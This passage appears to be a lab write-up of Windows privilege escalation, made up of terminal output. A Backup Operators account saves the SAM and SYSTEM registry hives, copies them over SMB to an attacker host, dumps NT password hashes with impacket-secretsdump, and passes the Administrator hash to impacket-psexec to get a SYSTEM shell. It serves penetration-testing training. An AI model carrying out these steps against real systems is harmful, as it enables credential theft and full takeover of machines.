Local Group Memberships      *Backup Operators     *Users                
Global Group memberships     *None                 
The command completed successfully.
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-smbserver -smb2support -username kali -password kali share .
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies
```
```cmd
C:\Windows\system32>whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeBackupPrivilege             Back up files and directories             Disabled
SeRestorePrivilege            Restore files and directories             Disabled
SeShutdownPrivilege           Shut down the system                      Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeUndockPrivilege             Remove computer from docking station      Disabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
SeTimeZonePrivilege           Change the time zone                      Disabled
```
```powershell
C:\Windows\system32>reg save hklm\system c:\users\public\system.hive
reg save hklm\system c:\users\public\system.hive
The operation completed successfully.

C:\Windows\system32>reg save hklm\sam c:\users\public\sam.hive
reg save hklm\sam c:\users\public\sam.hive
The operation completed successfully.

C:\Windows\system32>net use x: \\192.168.45.219\share /user:kali kali
net use x: \\192.168.45.219\share /user:kali kali
The command completed successfully.

C:\Windows\system32>copy c:\users\public\sam.hive x:\
copy c:\users\public\sam.hive x:\
        1 file(s) copied.

C:\Windows\system32>copy c:\users\public\system.hive x:\
copy c:\users\public\system.hive x:\
        1 file(s) copied.
```

```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-secretsdump -sam sam.hive -system system.hive LOCAL 
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0xb4999e49259682622dcc1e3a1636ff45
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:8f518eb35353d7a83d27e7fe457664e5:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:856f13362db36284f7d964120d794a98:::
enterpriseadmin:1001:aad3b435b51404eeaad3b435b51404ee:d94267c350fc02154f2aff04d384b354:::
diana:1002:aad3b435b51404eeaad3b435b51404ee:3f2e7dddbe7a42d8978c1689b67297f3:::
alex:1003:aad3b435b51404eeaad3b435b51404ee:821036ef8b6f43194779f6fca426f3f7:::
enterpriseuser:1004:aad3b435b51404eeaad3b435b51404ee:b875ee792421982ebcfa8217340ef376:::
offsec:1005:aad3b435b51404eeaad3b435b51404ee:d2ce08a1ee362158863d47d478b2622e:::
[*] Cleaning up..
```
```bash
┌──(kali㉿kali)-[~/Desktop]
└─$ impacket-psexec -hashes :8f518eb35353d7a83d27e7fe457664e5 administrator@192.168.234.222                  
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Requesting shares on 192.168.234.222.....
[*] Found writable share ADMIN$
[*] Uploading file FcTDyJrn.exe
[*] Opening SVCManager on 192.168.234.222.....
[*] Creating service HGpf on 192.168.234.222.....
[*] Starting service HGpf.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.22000.978]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32> whoami
nt authority\system

```

---

## 🔗 資料來源 (References)
- [HackMD 原始筆記 - Windows 提權](https://hackmd.io/@5JVAxiEFSz-M2n3hGZoxgQ/r1N7roScbe)
